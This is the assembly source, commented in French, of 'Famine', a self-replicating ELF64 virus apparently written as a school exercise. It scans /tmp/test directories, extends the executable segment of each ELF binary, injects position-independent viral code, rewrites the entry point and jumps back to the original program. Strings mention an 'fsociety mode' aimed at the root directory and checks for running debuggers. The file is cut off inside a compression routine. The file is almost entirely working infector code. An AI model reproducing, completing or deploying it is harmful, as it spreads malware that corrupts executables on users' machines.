;------------------------------------------------------------------------
;
;  ███████████   █████████   ██████   ██████ █████ ██████   █████ ██████████
; ░░███░░░░░░█  ███░░░░░███ ░░██████ ██████ ░░███ ░░██████ ░░███ ░░███░░░░░█
;  ░███   █ ░  ░███    ░███  ░███░█████░███  ░███  ░███░███ ░███  ░███  █ ░
;  ░███████    ░███████████  ░███░░███ ░███  ░███  ░███░░███░███  ░██████
;  ░███░░░█    ░███░░░░░███  ░███ ░░░  ░███  ░███  ░███ ░░██████  ░███░░█
;  ░███  ░     ░███    ░███  ░███      ░███  ░███  ░███  ░░█████  ░███ ░   █
;  █████       █████   █████ █████     █████ █████ █████  ░░█████ ██████████
; ░░░░░       ░░░░░   ░░░░░ ░░░░░     ░░░░░ ░░░░░ ░░░░░    ░░░░░ ░░░░░░░░░░
;
;            Famine version 1.0 (c)oded by hulefevr
;------------------------------------------------------------------------
;
; FAMINE - Virus ELF64 auto-réplicant
;
; Fonctionnement:
; 1. Scanne les répertoires /tmp/test et /tmp/test2
; 2. Pour chaque fichier ELF64 trouvé:
;    - Vérifie qu'il n'est pas déjà infecté (recherche signature)
;    - Étend le segment TEXT (PT_LOAD exécutable)
;    - Injecte le payload viral à la fin du segment
;    - Modifie l'entry point pour pointer vers le code viral
;    - Patche un jump pour retourner au code original
; 3. Quand un binaire infecté s'exécute:
;    - Le code viral s'exécute en premier
;    - Il infecte d'autres fichiers (auto-réplication)
;    - Il saute vers le code original (transparence)
;
; Technique d'infection: Extension de segment PT_LOAD
; - Augmente p_filesz et p_memsz du segment TEXT
; - Écrit le payload viral après le code original
; - Position-independent code (PIC) pour fonctionner à toute adresse
;
;------------------------------------------------------------------------

bits 64                      ; Code 64-bit x86-64
%include "syscalls.inc"      ; Constantes syscall Linux

section .data

sig_msg db "TESTOS version 1.0 (c)oded by hulefevr", 0xA
sig_msg_len equ $ - sig_msg

infect_msg db "INFECT: ", 0xA
infect_msg_len equ $ - infect_msg

elf_msg     db "ELF64: ", 0
elf_msg_len equ $ - elf_msg

not_elf_msg     db "NOT ELF: ", 0
not_elf_msg_len equ $ - not_elf_msg

entry_prefix db "[entry] ", 0
entry_prefix_len equ $ - entry_prefix

hex_table db "0123456789ABCDEF"

bytes_msg db "Bytes read: ", 0xA
bytes_msg_len equ $ - bytes_msg

space db ' '

nl db 0xA

path1 db "/tmp/test", 0
path2 db "/tmp/test2", 0

open_err        db "Error opening directory", 0xA
open_err_len equ $ - open_err

success_msg     db "Directory opened successfully", 0xA
success_msg_len equ $ - success_msg

processing_msg  db "Processing: ", 0
processing_msg_len equ $ - processing_msg

proc_path       db "/proc", 0
comm_str        db "comm", 0

cat_name        db "cat", 0
gdb_name        db "gdb", 0

forbidden_msg   db "Famine: infection blocked (", 0
forbidden_msg_len equ $ - forbidden_msg

forbidden_end   db ") is running", 0xA
forbidden_end_len equ $ - forbidden_end

root_path db "/", 0        ; utilisé en mode FSOCIETY

hello_msg_normal db "Famine ELF injector", 0xA
hello_msg_normal_len equ $ - hello_msg_normal

hello_msg_fsociety db "Famine ELF injector [fsociety mode]", 0xA
hello_msg_fsociety_len equ $ - hello_msg_fsociety

packed_msg db "[PACKED] ", 0
packed_msg_len equ $ - packed_msg

already_infected_msg db "[ALREADY INFECTED - SKIPPED] ", 0
already_infected_msg_len equ $ - already_infected_msg

; Structure pour stocker le payload compressé
packer_magic db "PACK"
packer_magic_len equ $ - packer_magic

section .text
global _start

; ----------------------------------------
; Stub simple qui saute vers l'original
; ----------------------------------------
section .text
global _start

; ========================================
; VIRAL PAYLOAD - Code injecté dans les fichiers infectés
; ========================================
viral_payload_start:

viral_entry:
	; Sauvegarder tous les registres sur la pile originale
	push rax
	push rbx
	push rcx
	push rdx
	push rsi
	push rdi
	push rbp
	push r8
	push r9
	push r10
	push r11
	push r12
	push r13
	push r14
	push r15
	pushfq
	
	; ÉTAPE 1: Allouer une pile séparée avec mmap pour éviter la corruption
	; mmap(NULL, 65536, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)
	mov rax, SYS_mmap           ; syscall mmap = 9
	xor rdi, rdi                ; addr = NULL (le kernel choisit l'adresse)
	mov rsi, 65536              ; length = 64KB (largement suffisant pour notre pile)
	mov rdx, 0x3                ; prot = PROT_READ | PROT_WRITE
	mov r10, 0x22               ; flags = MAP_PRIVATE | MAP_ANONYMOUS
	mov r8, -1                  ; fd = -1 (pas de fichier)
	xor r9, r9                  ; offset = 0
	syscall
	
	; Vérifier si mmap a réussi
	cmp rax, 0
	jl .skip_infection          ; Si erreur (rax < 0), sauter l'infection
	
	; Sauvegarder les pointeurs critiques
	; r14 = adresse de base de la mmap (pour munmap plus tard)
	; r15 = pile originale (pour revenir après)
	mov r14, rax                ; r14 = adresse mmap
	mov r15, rsp                ; r15 = pile originale (avec registres sauvegardés)
	
	; Basculer vers la nouvelle pile
	; Les piles x86-64 grandissent vers le bas, donc on pointe vers le haut
	add rax, 65536              ; rax = sommet de la pile allouée
	mov rsp, rax                ; Basculer vers notre nouvelle pile
	
	; ÉTAPE 2: Calculer l'adresse de base du code viral (technique PIC)
	call .get_base              ; Push l'adresse de retour
.get_base:
	pop rbp                     ; rbp = adresse de .get_base
	sub rbp, (.get_base - viral_entry)  ; rbp = adresse de viral_entry en mémoire
	
	; ÉTAPE 3: Lancer l'infection des répertoires cibles
	; On est maintenant sur notre propre pile, isolés du programme hôte
	
	; Infecter /tmp/test
	lea rdi, [rbp + (viral_path1 - viral_entry)]
	lea rax, [rbp + (viral_process_dir - viral_entry)]
	call rax
	
	; Infecter /tmp/test2
	lea rdi, [rbp + (viral_path2 - viral_entry)]
	lea rax, [rbp + (viral_process_dir - viral_entry)]
	call rax
	
	; ÉTAPE 4: Restaurer la pile originale
	mov rsp, r15                ; Revenir à la pile originale
	
	; ÉTAPE 5: Libérer la pile allouée avec munmap
	mov rax, SYS_munmap         ; syscall munmap = 11
	mov rdi, r14                ; addr = adresse de base de la mmap
	mov rsi, 65536              ; length = 64KB
	syscall
	
	jmp .restore_and_jump       ; Sauter à la restauration des registres
	
.skip_infection:
	; Si mmap a échoué, on saute directement à la restauration
	; (rsp pointe toujours vers la pile originale avec les registres sauvegardés)
	
.restore_and_jump:
	; Restaurer tous les registres depuis la pile originale
	popfq
	pop r15
	pop r14
	pop r13
	pop r12
	pop r11
	pop r10
	pop r9
	pop r8
	pop rbp
	pop rdi
	pop rsi
	pop rdx
	pop rcx
	pop rbx
	pop rax
	
	; Sauter vers l'entry point original (sera patché)
.jmp_to_original:
	db 0xE9                     ; jmp rel32
	dd 0x41414141               ; offset vers original entry

; ----------------------------------------
; Données embarquées dans le payload viral
; ----------------------------------------
viral_path1: db "/tmp/test", 0   ; Premier répertoire cible
viral_path2: db "/tmp/test2", 0  ; Deuxième répertoire cible

; ========================================
; viral_process_dir - Scanner et infecter un répertoire
; ========================================
; Fonction qui parcourt un répertoire et infecte tous les fichiers ELF64 trouvés
;
; Paramètres:
;   rdi = path du répertoire à scanner
;   rbp = adresse de base du code viral (pour PIC)
;
; Fonctionnement:
;   1. Ouvre le répertoire avec openat()
;   2. Lit UNE SEULE FOIS les entrées avec getdents64 (évite boucles infinies)
;   3. Pour chaque fichier régulier (DT_REG), appelle viral_process_file
;   4. Ferme le répertoire
;
; Note: Ne lit qu'une fois pour éviter de réinfecter indéfiniment
; ----------------------------------------
viral_process_dir:
	; Sauvegarder les registres callee-saved (convention System V AMD64)
	push r12                ; Sera utilisé pour l'offset dans le buffer
	push r13                ; Sera utilisé pour stocker le nombre de bytes lus
	push r14                ; Sera utilisé pour le file descriptor du répertoire
	push r15                ; Sera utilisé comme pointeur vers le buffer
	
	; Allouer 512 bytes sur la pile pour stocker les résultats de getdents64
	; getdents64 remplit ce buffer avec struct linux_dirent64
	sub rsp, 512
	
	mov r15, rsp            ; r15 pointe vers le buffer alloué
	
	; Ouvrir le répertoire avec openat(AT_FDCWD, path, O_RDONLY|O_DIRECTORY, 0)
	mov rax, SYS_openat     ; syscall openat = 257
	mov rsi, rdi            ; rsi = path du répertoire (passé en paramètre)
	mov rdi, -100           ; AT_FDCWD = -100 (répertoire courant)
	mov rdx, O_RDONLY | O_DIRECTORY  ; Flags: lecture seule + doit être un répertoire
	mov r10, 0              ; mode (ignoré pour O_RDONLY)
	syscall
	cmp rax, 0              ; Vérifier si ouverture réussie
	jl .vdir_error          ; Si rax < 0, erreur -> sortir
	
	mov r14, rax            ; r14 = file descriptor du répertoire ouvert
	
	; Lire les entrées du répertoire avec getdents64(fd, buffer, 512)
	; Retourne struct linux_dirent64 dans le buffer
	; IMPORTANT: On ne lit qu'UNE SEULE FOIS pour éviter les boucles infinies
	; (si on réinfectait pendant la lecture, on lirait les nouveaux fichiers infectés)
	mov rax, SYS_getdents64 ; syscall getdents64 = 217
	mov rdi, r14            ; rdi = fd du répertoire
	mov rsi, r15            ; rsi = buffer où stocker les résultats
	mov rdx, 512            ; rdx = taille du buffer
	syscall
	
	cmp rax, 0              ; Vérifier le nombre de bytes lus
	jle .vdir_close         ; Si <= 0, plus rien à lire ou erreur -> fermer
	
	mov r13, rax            ; r13 = nombre total de bytes lus
	xor r12, r12            ; r12 = offset actuel dans le buffer (commence à 0)
	
; Boucle de traitement des entrées du répertoire
.vdir_entry_loop:
	cmp r12, r13            ; Comparer offset avec bytes lus
	jge .vdir_close         ; Si offset >= bytes lus, tous traités -> fermer
	
	lea rbx, [r15 + r12]    ; rbx = pointeur vers struct linux_dirent64 actuel
							; struct linux_dirent64 { d_ino, d_off, d_reclen, d_type, d_name[] }
	
	; Vérifier si c'est un fichier régulier
	movzx rax, word [rbx + 16]  ; d_reclen = taille de cette entrée (offset +16)
	cmp byte [rbx + 18], 8      ; d_type (offset +18): 8 = DT_REG (fichier régulier)
	jne .vdir_next_entry        ; Si pas un fichier régulier, passer au suivant
	
	; C'est un fichier régulier -> tenter de l'infecter
	lea rdi, [rbx + 19]     ; d_name commence à l'offset +19 dans linux_dirent64
	lea rax, [rbp + (viral_process_file - viral_entry)]  ; Calculer l'adresse de viral_process_file (PIC)
	call rax                ; Appeler la fonction d'infection pour ce fichier
	
.vdir_next_entry:
	; Passer à l'entrée suivante dans le buffer
	movzx rax, word [rbx + 16]  ; rax = d_reclen (taille de l'entrée actuelle)
	add r12, rax            ; Avancer l'offset de d_reclen bytes
	jmp .vdir_entry_loop    ; Continuer avec la prochaine entrée
	
.vdir_close:
	; Fermer le file descriptor du répertoire
	mov rax, SYS_close      ; syscall close = 3
	mov rdi, r14            ; rdi = fd du répertoire
	syscall
	
.vdir_error:
	; Nettoyer et retourner
	add rsp, 512            ; Libérer le buffer getdents64
	pop r15                 ; Restaurer les registres sauvegardés
	pop r14
	pop r13
	pop r12
	ret                     ; Retourner à l'appelant

; ========================================
; viral_process_file - Infecter un fichier ELF64
; ========================================
; Fonction principale d'infection qui modifie un fichier ELF64
;
; Paramètres:
;   rdi = nom du fichier à infecter (relatif au répertoire courant)
;   rbp = adresse de base du code viral (pour copier le payload)
;
; Algorithme d'infection:
;   1. Ouvrir le fichier en lecture/écriture
;   2. Lire et vérifier l'en-tête ELF64 (magic, classe)
;   3. Vérifier si déjà infecté (recherche signature "TESTOS")
;   4. Lire les program headers (PT_LOAD, etc.)
;   5. Trouver le segment TEXT (PT_LOAD executable)
;   6. Calculer la nouvelle entry point = vaddr + filesz_original
;   7. Étendre p_filesz et p_memsz du segment TEXT
;   8. Écrire les program headers modifiés
;   9. Copier le payload viral à la fin du segment TEXT
;  10. Patcher le jump pour retourner à l'entry original
;  11. Modifier e_entry dans l'en-tête ELF
;  12. Écrire l'en-tête ELF modifié
;
; Buffers sur la pile:
;   [rsp+0...63]     : En-tête ELF (64 bytes)
;   [rsp+64...8255]  : Buffer multi-usage (program headers OU signature check)
; ----------------------------------------
viral_process_file:
	; Sauvegarder les registres
	push rbx                ; Sera utilisé pour l'offset d'injection
	push r12                ; Sera utilisé pour le file descriptor
	push r13                ; Sera utilisé pour l'entry point original
	push r14                ; Sera utilisé comme pointeur vers buffer program headers
	push r15                ; Sera utilisé comme pointeur vers en-tête ELF
	
	; Allouer de l'espace sur la pile pour nos buffers
	sub rsp, 8256           ; 64 bytes (ELF header) + 8192 bytes (buffer multi-usage)
	
	mov r15, rsp            ; r15 = pointeur vers l'en-tête ELF (64 bytes)
	lea r14, [rsp + 64]     ; r14 = pointeur vers buffer multi-usage (8192 bytes)
							; Ce buffer sert pour:
							; - Chercher la signature d'infection
							; - Lire les program headers
	
	; ÉTAPE 1: Ouvrir le fichier en lecture/écriture
	mov rax, SYS_openat     ; syscall openat = 257
	mov rsi, rdi            ; rsi = nom du fichier (passé en paramètre)
	mov rdi, -100           ; AT_FDCWD = répertoire courant
	mov rdx, O_RDWR         ; Flags: lecture ET écriture (nécessaire pour modifier)
	mov r10, 0              ; mode (ignoré car on n'utilise pas O_CREAT)
	syscall
	
	cmp rax, 0              ; Vérifier si l'ouverture a réussi
	jl .vfile_end           ; Si rax < 0, échec -> sortir immédiatement
	mov r12, rax            ; r12 = file descriptor (sauvegardé pour toute la fonction)
	
	; ÉTAPE 2: Lire l'en-tête ELF (64 bytes pour ELF64)
	mov rax, SYS_read       ; syscall read = 0
	mov rdi, r12            ; rdi = fd
	mov rsi, r15            ; rsi = buffer pour l'en-tête (r15)
	mov rdx, 64             ; rdx = taille de l'en-tête ELF64
	syscall
	
	cmp rax, 64             ; Vérifier qu'on a bien lu 64 bytes
	jl .vfile_close         ; Si moins, fichier invalide -> fermer et sortir
	
	; ÉTAPE 3: Vérifier que c'est un fichier ELF64 valide
	; Structure ELF header:
	;   [0-3]   : e_ident[0-3] = magic number (0x7F 'E' 'L' 'F')
	;   [4]     : e_ident[EI_CLASS] = 1 (32-bit) ou 2 (64-bit)
	cmp dword [r15], 0x464C457F  ; Vérifier magic: 0x7F + "ELF" en little-endian
	jne .vfile_close        ; Si pas ELF, ignorer ce fichier
	cmp byte [r15 + 4], 2   ; Vérifier EI_CLASS = 2 (ELFCLASS64)
	jne .vfile_close        ; Si pas 64-bit, ignorer (on ne gère que ELF64)
	
	; ÉTAPE 4: Vérifier si le fichier est déjà infecté
	; Méthode: chercher la chaîne unique "(c)oded by hulefevr" dans le fichier
	; On lit le fichier par blocs de 8KB jusqu'à trouver la signature ou EOF
	
	; Revenir au début du fichier
	mov rax, SYS_lseek      ; syscall lseek = 8
	mov rdi, r12            ; rdi = fd
	xor rsi, rsi            ; rsi = 0 (offset = début du fichier)
	mov rdx, SEEK_SET       ; rdx = SEEK_SET (positionnement absolu)
	syscall
	
	; r10 sera utilisé comme compteur d'offset
	xor r10, r10            ; r10 = 0

; Boucle de lecture par blocs
.vfile_read_block:
	mov rax, SYS_read       ; syscall read = 0
	mov rdi, r12            ; rdi = fd
	mov rsi, r14            ; rsi = buffer (r14 = 8192 bytes disponibles)
	mov rdx, 8192           ; rdx = lire 8KB maximum
	syscall
	
	cmp rax, 0              ; EOF ou erreur?
	jle .vfile_do_infect    ; Oui -> signature non trouvée, on peut infecter
	
	cmp rax, 19             ; Assez de bytes pour chercher?
	jl .vfile_do_infect     ; Non, fichier trop petit
	
	; Chercher la chaîne "(c)oded by hulefevr" byte par byte dans ce bloc
	mov rcx, rax            ; rcx = nombre de bytes effectivement lus
	sub rcx, 18             ; Soustraire la longueur -1 (19-1=18)
	jle .vfile_read_next_block ; Bloc trop petit pour contenir la signature
	mov rdi, r14            ; rdi = pointeur de recherche (début du buffer)
	
; Boucle de recherche de signature dans le bloc courant
.vfile_check_sig:
	; Comparer les 19 caractères "(c)oded by hulefevr"
	cmp byte [rdi], '('
	jne .vfile_check_next
	cmp byte [rdi+1], 'c'
	jne .vfile_check_next
	cmp byte [rdi+2], ')'
	jne .vfile_check_next
	cmp byte [rdi+3], 'o'
	jne .vfile_check_next
	cmp byte [rdi+4], 'd'
	jne .vfile_check_next
	cmp byte [rdi+5], 'e'
	jne .vfile_check_next
	cmp byte [rdi+6], 'd'
	jne .vfile_check_next
	cmp byte [rdi+7], ' '
	jne .vfile_check_next
	cmp byte [rdi+8], 'b'
	jne .vfile_check_next
	cmp byte [rdi+9], 'y'
	jne .vfile_check_next
	cmp byte [rdi+10], ' '
	jne .vfile_check_next
	cmp byte [rdi+11], 'h'
	jne .vfile_check_next
	cmp byte [rdi+12], 'u'
	jne .vfile_check_next
	cmp byte [rdi+13], 'l'
	jne .vfile_check_next
	cmp byte [rdi+14], 'e'
	jne .vfile_check_next
	cmp byte [rdi+15], 'f'
	jne .vfile_check_next
	cmp byte [rdi+16], 'e'
	jne .vfile_check_next
	cmp byte [rdi+17], 'v'
	jne .vfile_check_next
	cmp byte [rdi+18], 'r'
	jne .vfile_check_next
	
	; Si on arrive ici, tous les caractères matchent = signature trouvée!
	; Le fichier est déjà infecté -> ne pas réinfecter
	jmp .vfile_close
	
.vfile_check_next:
	; Passer au byte suivant
	inc rdi                 ; Avancer d'un byte
	dec rcx                 ; Décrémenter le compteur
	jnz .vfile_check_sig    ; Continuer si pas fini

.vfile_read_next_block:
	; Vérifier si on a dépassé la limite de 128KB
	add r10, 8192
	cmp r10, 131072         ; 128KB
	jge .vfile_do_infect    ; Limite atteinte, considérer comme non infecté
	jmp .vfile_read_block   ; Lire le bloc suivant
	
; Si on arrive ici, signature non trouvée -> fichier sain, on peut infecter!
.vfile_do_infect:
	; ÉTAPE 5: Lire l'en-tête ELF
	mov rax, SYS_lseek      ; Revenir au début
	mov rdi, r12            ; rdi = fd
	xor rsi, rsi            ; rsi = 0 (offset = début du fichier)
	mov rdx, SEEK_SET       ; rdx = SEEK_SET (positionnement absolu)
	syscall
	; Lire l'en-tête ELF dans r15
	mov rax, SYS_read       ; syscall read = 0
	mov rdi, r12            ; rdi = fd
	mov rsi, r15            ; rsi = buffer en-tête ELF
	mov rdx, 64             ; rdx = 64 bytes
	syscall
	
	; Sauvegarder l'entry point original (avant modification)
	mov r13, [r15 + 24]     ; r13 = e_entry (offset 0x18 dans ELF header)
							; C'est l'adresse où le programme commence normalement
	
	; ÉTAPE 6: Lire tous les program headers
	; Program headers décrivent comment charger le programme en mémoire (segments)
	mov r11, [r15 + 0x20]       ; r11 = e_phoff (offset des program headers dans le fichier)
	movzx r10, word [r15 + 0x38] ; r10 = e_phnum (nombre de program headers)
	
	; Se positionner au début des program headers
	mov rax, SYS_lseek      ; syscall lseek = 8
	mov rdi, r12            ; rdi = fd
	mov rsi, r11            ; rsi = offset (e_phoff)
	mov rdx, SEEK_SET       ; rdx = SEEK_SET
	syscall
	
	; Calculer la taille totale des program headers
	mov rax, r10            ; rax = nombre de headers
	imul rax, PHDR_SIZE     ; rax = nombre × taille d'un header (56 bytes en ELF64)
	mov r8, rax             ; r8 = taille totale à lire
	
	; Lire tous les program headers d'un coup dans r14
	mov rax, SYS_read       ; syscall read = 0
	mov rdi, r12            ; rdi = fd
	mov rsi, r14            ; rsi = buffer (réutilise le buffer de 8KB)
	mov rdx, r8             ; rdx = taille à lire
	syscall
	
	; ÉTAPE 7: Chercher le segment TEXT (PT_LOAD avec flag EXEC)
	; Le segment TEXT contient le code exécutable du programme
	xor rcx, rcx            ; rcx = index du program header courant (commence à 0)
	mov r9, r14             ; r9 = pointeur vers le program header courant
	
.vfile_find_text:
	cmp rcx, r10            ; Comparer index avec nombre total
	jge .vfile_close        ; Si on a tout parcouru sans trouver, sortir
	
	; Vérifier si c'est un segment PT_LOAD (type = 1)
	cmp dword [r9], PT_LOAD ; p_type (offset 0x00) doit être PT_LOAD
	jne .vfile_next_phdr    ; Si pas LOAD, passer au suivant
	
	; Vérifier si le segment est exécutable
	mov eax, [r9 + 4]       ; rax = p_flags (offset 0x04)"
	test eax, PF_X          ; Vérifier le flag EXEC (bit 0x1)
	jz .vfile_next_phdr     ; Si pas exécutable, passer au suivant
	
	; Segment TEXT trouvé!
	jmp .vfile_extend_segment
	
.vfile_next_phdr:
	add r9, PHDR_SIZE       ; Avancer au program header suivant
	inc rcx                 ; Incrémenter l'index
	jmp .vfile_find_text
	
.vfile_extend_segment:
	; r9 = segment TEXT, r13 = original entry, r15 = elf_hdr buf, r14 = phdr buf
	mov rcx, [r9 + 0x08]        ; p_offset
	mov rax, [r9 + 0x20]        ; p_filesz original
	push rax                    ; sauver filesz original
	mov rbx, rax
	add rbx, rcx                ; rbx = injection offset dans le fichier
	
	mov rdx, [r9 + 0x10]        ; p_vaddr
	add rdx, rax                ; nouvelle vaddr = vaddr + filesz
	push rdx                    ; sauver nouvelle entry vaddr
	
	; Calculer taille du viral payload
	lea rax, [rbp + (viral_payload_end - viral_payload_start)]
	sub rax, rbp
	push rax                    ; sauver viral_size
	
	; Étendre le segment
	add [r9 + 0x20], rax        ; p_filesz += viral_size
	add [r9 + 0x28], rax        ; p_memsz += viral_size
	
	; Réécrire les program headers
	mov rax, [r15 + 0x20]       ; e_phoff
	push rax                    ; sauver e_phoff
	mov rax, SYS_lseek          ; syscall lseek = 8
	mov rdi, r12                ; rdi = fd
	pop rsi                     ; rsi = e_phoff
	mov rdx, SEEK_SET           ; rdx = SEEK_SET
	syscall
	
   mov rax, SYS_write           ; syscall write = 1
	mov rdi, r12                ; rdi = fd
	mov rsi, r14                ; rsi = buffer program headers
	mov rdx, r8                 ; rdx = taille totale des program headers
	syscall
	
	; Injecter le viral payload
	mov rax, SYS_lseek
	mov rdi, r12
	mov rsi, rbx                ; injection offset
	mov rdx, SEEK_SET
	syscall
	
	; IMPORTANT: On ne peut PAS écrire directement depuis rbp car le payload
	; en mémoire contient déjà un jump patché (de l'infection précédente).
	; On doit copier le payload dans un buffer, patcher le jump, puis écrire.
	
	; Calculer la taille du payload
	pop rdx                     ; rdx = viral_size (on le pop maintenant)
	pop r10                     ; r10 = nouvelle entry vaddr
	pop rax                     ; rax = ancien filesz
	
	; Copier le payload viral dans le buffer (partie haute de r14)
	; r14 pointe vers un buffer de 8KB, on utilise la 2ème moitié
	push rsi                    ; Sauver rsi
	push rdi                    ; Sauver rdi
	push rcx                    ; Sauver rcx
	
	mov rsi, rbp                ; Source = viral_entry en mémoire
	lea rdi, [r14 + 4096]       ; Destination = 2ème moitié du buffer (4KB offset)
	mov rcx, rdx                ; Taille = viral_size
	rep movsb                   ; Copier byte par byte
	
	pop rcx                     ; Restaurer rcx
	pop rdi                     ; Restaurer rdi
	pop rsi                     ; Restaurer rsi
	
	; Calculer et patcher l'offset du jump dans le BUFFER
	mov rax, r13                ; rax = original entry
	sub rax, r10                ; rax = entry_original - nouvelle_entry
	sub rax, (viral_entry.jmp_to_original - viral_entry + 5)
	; Écrire l'offset dans le buffer
	mov [r14 + 4096 + (viral_entry.jmp_to_original - viral_entry + 1)], eax
	
	; Écrire le payload patchéé depuis le buffer
	mov rax, SYS_write
	mov rdi, r12
	lea rsi, [r14 + 4096]       ; Source = buffer avec payload patchéé
	; rdx contient déjà viral_size
	syscall
	
	; ÉTAPE 11: Modifier l'entry point dans l'en-tête ELF
	; r10 contient déjà la nouvelle_entry vaddr
	mov [r15 + 24], r10         ; e_entry (offset 0x18) = nouvelle_entry (r10)
	
	; Revenir au début du fichier pour écrire l'en-tête modifié
	mov rax, SYS_lseek          ; syscall lseek = 8
	mov rdi, r12                ; rdi = fd
	xor rsi, rsi                ; rsi = 0 (début du fichier)
	mov rdx, SEEK_SET           ; rdx = SEEK_SET (positionnement absolu)
	syscall
	
	; Écrire l'en-tête ELF modifié (avec le nouveau entry point)
	mov rax, SYS_write          ; syscall write = 1
	mov rdi, r12                ; rdi = fd
	mov rsi, r15                ; rsi = buffer contenant l'en-tête ELF modifié
	mov rdx, 64                 ; rdx = 64 bytes (taille de l'en-tête ELF64)
	syscall                     ; INFECTION TERMINÉE !
	
; Sortie de la fonction viral_process_file
.vfile_close:
	; Fermer le fichier (infecté ou non)
	mov rax, SYS_close          ; syscall close = 3
	mov rdi, r12                ; rdi = fd du fichier
	syscall
	
.vfile_end:
	; Nettoyer la pile et restaurer les registres
	add rsp, 8256               ; Libérer les buffers (ELF header + buffer 8KB)
	pop r15                     ; Restaurer r15 (pointeur ELF header)
	pop r14                     ; Restaurer r14 (pointeur buffer)
	pop r13                     ; Restaurer r13 (entry point original)
	pop r12                     ; Restaurer r12 (file descriptor)
	pop rbx                     ; Restaurer rbx (offset d'injection)
	ret                         ; Retourner à l'appelant

; ========================================
; FIN DU PAYLOAD VIRAL
; ========================================
; Signature d'infection (doit être les 40 derniers bytes du payload)
; Utilisée pour vérifier si un fichier est déjà infecté
viral_sig: db "TESTOS version 1.0 (c)oded by hulefevr", 0xA  ; 40 bytes

; Tout le code entre viral_payload_start et viral_payload_end sera copié
; dans les fichiers infectés.
viral_payload_end:
viral_payload_size equ viral_payload_end - viral_payload_start

; ========================================
; SECTION: CODE DU PROGRAMME PRINCIPAL FAMINE
; ========================================
; Le code ci-dessous N'EST PAS dans le payload viral.
; C'est le programme principal qui lance l'infection initiale.

; ----------------------------------------
; unpacker_stub - Stub simple pour tests
; ----------------------------------------
; Ce stub n'est actuellement pas utilisé mais pourrait servir
; pour des tests de décompression ou d'unpacking.
unpacker_stub:
	db 0xE9                     ; Opcode: jmp rel32 (jump relatif 32-bit)
	dd 0x41414141               ; Offset relatif (placeholder à patcher)
	; Padding avec des NOPs (instructions vides)
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	
unpacker_stub_end:
unpacker_stub_size equ unpacker_stub_end - unpacker_stub

; ========================================
; FONCTIONS UTILITAIRES
; ========================================

; ----------------------------------------
; ft_strlen0 - Calculer la longueur d'une chaîne terminée par \0
; ----------------------------------------
; Paramètres:
;   rsi = pointeur vers la chaîne (null-terminated)
; Retour:
;   rdx = longueur de la chaîne (sans le \0)
; ----------------------------------------
ft_strlen0:
	xor rdx, rdx                ; rdx = 0 (compteur de longueur)
.len_loop:
	mov al, [rsi + rdx]         ; Lire le caractère à l'offset rdx
	cmp al, 0                   ; Est-ce le caractère nul \0 ?
	je .len_done                ; Si oui, terminé
	inc rdx                     ; Sinon, incrémenter le compteur
	jmp .len_loop               ; Continuer la boucle
.len_done:
	ret                         ; Retourner avec rdx = longueur

; ----------------------------------------
; ft_putstr - Écrire une chaîne sur un file descriptor
; ----------------------------------------
; Paramètres:
;   rdi = file descriptor (1 = stdout, 2 = stderr)
;   rsi = pointeur vers le buffer
;   rdx = longueur à écrire
; Retour:
;   rax = nombre de bytes écrits (ou erreur si négatif)
; ----------------------------------------
ft_putstr:
	mov rax, SYS_write          ; syscall write = 1
	syscall                     ; Appel système
	ret

; ========================================
; ft_compress_rle - Compression RLE (Run-Length Encoding)
; ========================================
; Algorithme de compression simple qui encode les séquences répétées.
; Format:
;   - Si un byte se répète >= 3 fois: (count | 0x80), byte
;   - Sinon: écriture littérale du byte
;
; Paramètres:
;   rsi = pointeur vers le buffer source
;   rcx = longueur des données source
;   rdi = pointeur vers le buffer destination
; Retour:
;   rax = taille des données compressées
;
; Exemple:
;   "AAAABCD" -> (0x84, 'A', 'B', 'C', 'D')
;   0x84 = 0x80 | 4 (4 répétitions de 'A')
; ----------------------------------------
ft_compress_rle:
	; Sauvegarder les registres callee-saved
	push rbx
	push r8
	push r9
	push r10
	
	xor rax, rax            ; rax = compteur de taille compressée (résultat)
	xor r9, r9              ; r9 = index dans le buffer source
	
; Boucle principale de compression
.compress_loop:
	cmp r9, rcx                 ; Avons-nous traité tous les bytes source ?
	jge .compress_done          ; Si oui, terminé
	
	; Lire le byte courant
	mov bl, [rsi + r9]          ; bl = byte à analyser
	inc r9                      ; Avancer l'index source
	
	; Compter combien de fois ce byte se répète
	mov r8, 1                   ; r8 = compteur de répétitions (au moins 1)
	
; Sous-boucle: compter les répétitions du même byte
.count_repeat:
	cmp r9, rcx                 ; Fin du buffer source ?
	jge .write_sequence         ; Si oui, écrire ce qu'on a
	cmp r8, 127                 ; Maximum 127 répétitions (car bit 7 = flag)
	jge .write_sequence         ; Si atteint, écrire maintenant
	
	mov r10b, [rsi + r9]        ; Lire le byte suivant
	cmp r10b, bl                ; Est-il identique au byte actuel ?
	jne .write_sequence         ; Si différent, écrire la séquence
	
	; Le byte suivant est identique
	inc r8                      ; Incrémenter le compteur de répétitions
	inc r9                      ; Avancer dans le buffer source
	jmp .count_repeat           ; Continuer à compter
	
; Décider comment écrire la séquence (compressée ou littérale)
.write_sequence:
	; Si le byte se répète >= 3 fois, utiliser la compression
	cmp r8, 3                   ; Répétition >= 3 ?
	jge .write_compressed       ; Si oui, utiliser le format compressé
	
	; Sinon écrire en mode littéral (pas rentable de compresser 1 ou 2 bytes)
	mov [rdi], bl               ; Écrire le premier byte
	inc rdi                     ; Avancer dans le buffer destination
	inc rax                     ; Incrémenter la taille compressée
	
	; Écrire les bytes restants (s'il y en a)
	dec r8                      ; Décrémenter (on a déjà écrit 1)
.write_literals:
	cmp r8, 0                   ; Reste-t-il des bytes à écrire ?
	je .compress_loop           ; Si non, continuer avec le byte suivant
	mov [rdi], bl               ; Écrire le byte
	inc rdi                     ; Avancer le pointeur destination
	inc rax                     ; Incrémenter la taille
	dec r8                      ; Décrémenter le compteur
	jmp .write_literals         ; Continuer
	
; Écrire une séquence compressée (>= 3 répétitions)
.write_compressed:
	; Format: (count | 0x80), byte
	; Le bit 7 à 1 indique que c'est une séquence compressée
	or r8b, 0x80                ; Mettre le bit 7 à 1: count | 0x80
	mov [rdi], r8b              ; Écrire le count (avec flag)
	inc rdi                     ; Avancer le pointeur
	inc rax                     ; Incrémenter la taille
	
	; Écrire le byte qui se répète
	mov [rdi], bl               ; Écrire le byte
	inc rdi                     ; Avancer le pointeur
	inc rax                     ; Incrémenter la taille
	
	jmp .compress_loop          ; Continuer avec le byte suivant
	
.compress_done:
	pop r10
